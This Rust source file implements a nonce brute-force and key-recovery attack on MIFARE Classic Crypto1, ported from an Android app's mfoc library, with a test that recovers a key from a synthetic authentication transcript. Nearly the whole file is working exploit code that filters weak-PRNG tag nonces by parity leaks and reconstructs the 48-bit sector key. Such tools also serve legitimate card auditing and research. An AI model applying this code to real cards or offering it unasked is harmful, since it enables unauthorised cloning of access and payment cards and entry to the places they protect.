//! PCR532 / `libmfoc.so` `combrute` nonce brute-force attack.
//!
//! This is the "no-bug-card" fast path used by the Android app's `mfoc`
//! wrapper (`-X 22`, `-H 1`).  Instead of carrying a dictionary of keys, it
//! enumerates the upper 16 bits of a weak MIFARE Classic PRNG tag nonce,
//! derives the matching lower 16 bits, filters candidates with 10 parity
//! constraint bits reconstructed from the encrypted authentication words, and
//! then performs a `mfkey64`-style `lfsr_recovery64` key recovery for the
//! survivors.
//!
//! The parity mask args have the same nibble-spaced layout as the binary:
//! bit `4*i` in `*_par_err` corresponds to byte `i` (least-significant byte =
//! byte 0) of the corresponding encrypted word.  `parity_from_err` returns
//! corrected parity bits in the same nibble-spaced layout.

use rayon::prelude::*;

use crate::crypto1::{crypto1_get_lfsr, crypto1_word, lfsr_rollback_word, prng_successor};
use crate::key::Crypto1Key;
use crate::lfsr::lfsr_recovery64;

/// Highest upper-16-bit value enumerated by the original 16-thread loop.
pub const MAX_HI16: u32 = 0xfffe;

/// Inputs to the `combrute` solver.
///
/// Field order matches the eight `uint32_t` arguments of the reference
/// implementation:
/// `(uid, nt_enc, nt_par_err, nr_enc, ar_enc, ar_par_err, at_enc, at_par_err)`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct BruteForceInput {
    pub uid: u32,
    pub nt_enc: u32,
    pub nt_par_err: u16,
    pub nr_enc: u32,
    pub ar_enc: u32,
    pub ar_par_err: u16,
    pub at_enc: u32,
    pub at_par_err: u16,
}

impl BruteForceInput {
    /// Construct the 10-bit parity constraint used to filter nonce candidates.
    pub fn constraint(&self) -> u16 {
        let nt_par = parity_from_err(self.nt_enc, self.nt_par_err);
        let ar_par = parity_from_err(self.ar_enc, self.ar_par_err);
        let at_par = parity_from_err(self.at_enc, self.at_par_err);
        xored_bits(
            nt_par,
            self.nt_enc,
            ar_par,
            self.ar_enc,
            at_par,
            self.at_enc,
        )
    }
}

/// Recover corrected parity bits from an encrypted word and its error mask.
///
/// For byte `i` of `word` (byte 0 = least-significant byte), the returned bit
/// `4*i` is `~(parity(byte_i) ^ ((par_err >> (4*i)) & 1))`, matching the
/// reference `parity_from_err`.
#[inline]
pub fn parity_from_err(word: u32, par_err: u16) -> u32 {
    let mut out = 0u32;
    let mut i = 0u32;
    while i < 4 {
        let byte = ((word >> (8 * i)) & 0xff) as u8;
        let parity = byte.count_ones() & 1;
        let err = ((par_err >> (4 * i)) & 1) as u32;
        out |= (parity ^ err ^ 1) << (4 * i);
        i += 1;
    }
    out
}

#[inline(always)]
fn bit(word: u32, n: u32) -> u16 {
    ((word >> n) & 1) as u16
}

/// Reference `xored_bits`: combine corrected parity words with encrypted words.
///
/// The result is stored in a 16-bit word by `combrute`; only bits 0..=9 are
/// consumed by [`candidate_nonce`].  The upper bits of the C return value are
/// unspecified garbage and are returned as zero here.
pub fn xored_bits(
    nt_par: u32,
    nt_enc: u32,
    ar_par: u32,
    ar_enc: u32,
    at_par: u32,
    at_enc: u32,
) -> u16 {
    let mut out = 0u16;
    out |= bit(at_enc, 0) ^ bit(at_par, 4);
    out |= (bit(at_par, 8) ^ bit(at_enc, 8)) << 1;
    out |= (bit(at_par, 12) ^ bit(at_enc, 16)) << 2;
    out |= (bit(ar_par, 0) ^ bit(at_enc, 24)) << 3;
    out |= (bit(ar_enc, 0) ^ bit(ar_par, 4)) << 4;
    out |= (bit(ar_par, 8) ^ bit(ar_enc, 8)) << 5;
    out |= (bit(ar_par, 12) ^ bit(ar_enc, 16)) << 6;
    out |= (bit(nt_enc, 0) ^ bit(nt_par, 4)) << 7;
    out |= (bit(nt_par, 8) ^ bit(nt_enc, 8)) << 8;
    out |= (bit(nt_par, 12) ^ bit(nt_enc, 16)) << 9;
    out
}

#[inline(always)]
fn check_top(c: u32) -> u16 {
    bit(c, 16)
        ^ (bit(c, 24)
            ^ bit(c, 25)
            ^ bit(c, 26)
            ^ bit(c, 27)
            ^ bit(c, 28)
            ^ bit(c, 29)
            ^ bit(c, 30)
            ^ bit(c, 31))
        ^ 1
}

#[inline(always)]
fn check_a(c: u32) -> u16 {
    bit(c, 8) ^ (((c >> 16) as u8).count_ones() as u16 & 1) ^ 1
}

#[inline(always)]
fn check_b(c: u32) -> u16 {
    bit(c, 0) ^ (((c >> 8) as u8).count_ones() as u16 & 1) ^ 1
}

#[inline(always)]
fn check_mixed(p64: u32, p96: u32) -> u16 {
    ((p64 as u8).count_ones() as u16 & 1) ^ bit(p96, 24) ^ 1
}

/// Reference `candidate_nonce`: check a guessed weak-PRNG nonce against the
/// parity constraint.
///
/// `candidate` is `(hi << 16) | prng_successor(hi, 16)`.  When `skip_top_bit`
/// is false (mode 0, main thread in the reference binary), constraint bit 9 is
/// also checked.  The worker threads pass mode 1 (skip bit 9); their search
/// covers all `hi` values, so the effective search skips that bit.
pub fn candidate_nonce(constraint: u16, candidate: u32, skip_top_bit: bool) -> bool {
    let expected = |n: u32| (constraint >> n) & 1;
    if !skip_top_bit && expected(9) != check_top(candidate) {
        return false;
    }
    if expected(8) != check_a(candidate) || expected(7) != check_b(candidate) {
        return false;
    }
    let p64 = prng_successor(candidate, 64);
    if expected(6) != check_top(p64) || expected(5) != check_a(p64) || expected(4) != check_b(p64) {
        return false;
    }
    let p96 = prng_successor(candidate, 96);
    if expected(3) != check_mixed(p64, p96)
        || expected(2) != check_top(p96)
        || expected(1) != check_a(p96)
        || expected(0) != check_b(p96)
    {
        return false;
    }
    true
}

fn key_matches_transcript(
    uid: u32,
    nt: u32,
    nr_enc: u32,
    ar_enc: u32,
    at_enc: u32,
    key: Crypto1Key,
) -> bool {
    let ks2 = prng_successor(nt, 64) ^ ar_enc;
    let ks3 = prng_successor(nt, 96) ^ at_enc;
    let mut state = crate::crypto1::crypto1_create(key.to_u64());
    let _ = crypto1_word(&mut state, uid ^ nt, false);
    let _ = crypto1_word(&mut state, nr_enc, true);
    crypto1_word(&mut state, 0, false) == ks2 && crypto1_word(&mut state, 0, false) == ks3
}

fn recover_key_for_nonce(
    uid: u32,
    nt: u32,
    nr_enc: u32,
    ar_enc: u32,
    at_enc: u32,
) -> Option<Crypto1Key> {
    let ks2 = prng_successor(nt, 64) ^ ar_enc;
    let ks3 = prng_successor(nt, 96) ^ at_enc;
    for state in lfsr_recovery64(ks2, ks3) {
        // Match brute_thread: sanity-clock the recovered state once, then
        // roll back three zero words to compensate for that forward clock.
        let mut st = state;
        if crypto1_word(&mut st, 0, false) == 0 {
            continue;
        }
        lfsr_rollback_word(&mut st, 0, false);
        lfsr_rollback_word(&mut st, 0, false);
        lfsr_rollback_word(&mut st, 0, false);
        lfsr_rollback_word(&mut st, nr_enc, true);
        lfsr_rollback_word(&mut st, uid ^ nt, false);
        let key = Crypto1Key::from_u64(crypto1_get_lfsr(&st));
        if key_matches_transcript(uid, nt, nr_enc, ar_enc, at_enc, key) {
            return Some(key);
        }
    }
    None
}

/// Run the `combrute` nonce brute force and recover the 48-bit Crypto1 key.
///
/// The search space is the weak-PRNG nonce family
/// `(hi << 16) | prng_successor(hi, 16)` for `hi` in `0..=0xfffe`, distributed
/// across rayon worker threads.
pub fn recover_key(input: &BruteForceInput) -> Option<Crypto1Key> {
    let constraint = input.constraint();
    (0..=MAX_HI16).into_par_iter().find_map_any(|hi| {
        let candidate = prng_successor(hi, 16) | (hi << 16);
        if !candidate_nonce(constraint, candidate, true) {
            return None;
        }
        recover_key_for_nonce(
            input.uid,
            candidate,
            input.nr_enc,
            input.ar_enc,
            input.at_enc,
        )
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::crypto1::{crypto1_byte, crypto1_create, filter, oddparity8};

    #[test]
    fn parity_from_err_matches_nibble_layout() {
        assert_eq!(parity_from_err(0, 0), 0x1111);
        assert_eq!(parity_from_err(0, 0x1111), 0);
        // Byte 0 = 0x04 has odd parity 1 -> bit 0 cleared? parity=1 => 1^0^1=0.
        // Bytes 1..3 are zero -> bits 4/8/12 set.
        assert_eq!(parity_from_err(0x0000_0004, 0), 0x1110);
        assert_eq!(parity_from_err(0x8040_2010, 0), 0);
        // Error bit at nibble 4 flips only byte 1's output bit.
        assert_eq!(parity_from_err(0, 0x0010), 0x1101);
    }

    #[test]
    fn xored_bits_matches_candidate_checks_for_plain_transcript() {
        let hi = 0x1234u32;
        let candidate = prng_successor(hi, 16) | (hi << 16);
        let p64 = prng_successor(candidate, 64);
        let p96 = prng_successor(candidate, 96);
        let constraint = xored_bits(
            parity_from_err(candidate, 0),
            candidate,
            parity_from_err(p64, 0),
            p64,
            parity_from_err(p96, 0),
            p96,
        );
        assert!(candidate_nonce(constraint, candidate, false));
        assert!(candidate_nonce(constraint, candidate, true));
    }

    /// Encrypt one 32-bit word and return (ciphertext, wire parity bits).
    ///
    /// Wire order is MSB byte first, matching MIFARE Classic's byte order.
    /// `feed_plaintext` selects whether plaintext bits are fed into the LFSR
    /// (true for reader nonce Nr, false for zero-input response words).
    fn encrypt_word(
        state: &mut crate::crypto1::Crypto1State,
        plain: u32,
        feed_plaintext: bool,
    ) -> (u32, [u8; 4]) {
        let mut enc = 0u32;
        let mut parity = [0u8; 4];
        for (i, slot) in parity.iter_mut().enumerate() {
            let byte = ((plain >> (24 - 8 * i)) & 0xff) as u8;
            let ks = crypto1_byte(state, if feed_plaintext { byte } else { 0 }, false);
            let c = ks ^ byte;
            enc = (enc << 8) | c as u32;
            *slot = filter(state.odd) ^ oddparity8(byte);
        }
        (enc, parity)
    }

    fn parity_error_mask(enc: u32, parity: [u8; 4]) -> u16 {
        let mut mask = 0u16;
        for i in 0..4u32 {
            let byte = ((enc >> (8 * i)) & 0xff) as u8;
            let err = parity[(3 - i) as usize] ^ oddparity8(byte);
            mask |= (err as u16 & 1) << (4 * i);
        }
        mask
    }

    #[test]
    fn recover_key_from_synthetic_auth_transcript() {
        let key = 0xFFFF_FFFF_FFFFu64;
        let uid = 0x9C59_9B32u32;
        let hi = 12_345u32;
        let nt = prng_successor(hi, 16) | (hi << 16);
        let nr_plain = 0x1122_3344u32;
        let ar_plain = prng_successor(nt, 64);
        let at_plain = prng_successor(nt, 96);

        // Target-sector auth encrypted with the unknown key.
        let mut state = crypto1_create(key);
        let _ = crypto1_word(&mut state, uid ^ nt, false);
        let (nr_enc, nr_par) = encrypt_word(&mut state, nr_plain, true);
        let (ar_enc, ar_par) = encrypt_word(&mut state, ar_plain, false);
        let (at_enc, at_par) = encrypt_word(&mut state, at_plain, false);

        // Nested challenge Nt encrypted under the old (known-key) session.
        let old_session_key = 0x1234_5678_9ABCu64;
        let mut old_state = crypto1_create(old_session_key);
        let (nt_enc, nt_par) = encrypt_word(&mut old_state, nt, false);

        let input = BruteForceInput {
            uid,
            nt_enc,
            nt_par_err: parity_error_mask(nt_enc, nt_par),
            nr_enc,
            ar_enc,
            ar_par_err: parity_error_mask(ar_enc, ar_par),
            at_enc,
            at_par_err: parity_error_mask(at_enc, at_par),
        };
        let recovered = recover_key(&input).expect("combrute should recover key");
        assert_eq!(recovered.to_u64(), key);
        // nr_par is not part of combrute's input; silence unused warning while
        // documenting that the transcript contains it.
        let _ = nr_par;
    }
}
